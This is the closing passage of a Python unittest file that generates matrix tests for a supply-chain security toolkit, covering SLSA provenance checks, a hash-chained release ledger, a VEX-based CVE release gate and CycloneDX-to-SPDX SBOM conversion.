                oidc_identity="https://github.com/himanny607-boop/laabe-studio-devsecops-book-labs/.github/workflows/release.yml@refs/heads/main",
                provenance=prov,
                signature=sig,
            )
            self.assertEqual(r["verified"], ok)
        return _t
    setattr(TestSBOMProvenanceVEXAndLedger, f"test_slsa_digest_matrix_{_idx:02d}", _mk_slsa_mat(_idx))

for _idx in range(1, 21):
    def _mk_ledger_mat(i: int):
        def _t(self: unittest.TestCase) -> None:
            led = ContainerSupplyChainLedger(f"ctr-ledger-key-2027-{i:04d}".encode("utf-8"))
            dig = f"sha256:{i:064x}"
            for step in ("build", "sbom", "vex", "cosign", "admit"):
                led.append(step, dig, "PASS", {"run": i})
            v = led.verify_chain()
            self.assertTrue(v["valid"])
            self.assertEqual(v["records_verified"], 5)
        return _t
    setattr(TestSBOMProvenanceVEXAndLedger, f"test_ledger_chain_matrix_{_idx:02d}", _mk_ledger_mat(_idx))

for _idx in range(1, 21):
    def _mk_vex_combo(i: int):
        def _t(self: unittest.TestCase) -> None:
            cid = f"CVE-2027-{5000 + i}"
            sev = "CRITICAL" if i % 2 == 0 else "MEDIUM"
            vex = {cid: {"status": "fixed", "justification": "rebuilt_distroless"}} if i % 4 == 0 else {}
            r = self.vex_gate.evaluate([{"cve_id": cid, "severity": sev, "age_days": 3}], vex)
            expected_allow = (sev == "MEDIUM") or (i % 4 == 0)
            self.assertEqual(r["release_allowed"], expected_allow)
        return _t
    setattr(TestSBOMProvenanceVEXAndLedger, f"test_vex_combo_matrix_{_idx:02d}", _mk_vex_combo(_idx))

for _idx in range(1, 19):
    def _mk_spdx_count(i: int):
        def _t(self: unittest.TestCase) -> None:
            comps = [
                {"name": f"pkg-{j}", "version": f"1.{j}.0", "purl": f"pkg:deb/debian/pkg-{j}@1.{j}.0", "license": "MIT", "sha256": f"{j:064x}"}
                for j in range(1, i + 1)
            ]
            bom = self.sbom.build_cyclonedx("ghcr.io/laabe/svc", "sha256:" + "a" * 64, comps)
            self.assertTrue(self.sbom.validate_cyclonedx(bom)["valid"])
            spdx = self.sbom.convert_to_spdx_summary(bom)
            self.assertEqual(len(spdx["packages"]), i)
        return _t
    setattr(TestSBOMProvenanceVEXAndLedger, f"test_spdx_inventory_size_{_idx:02d}", _mk_spdx_count(_idx))


if __name__ == "__main__":
    unittest.main()
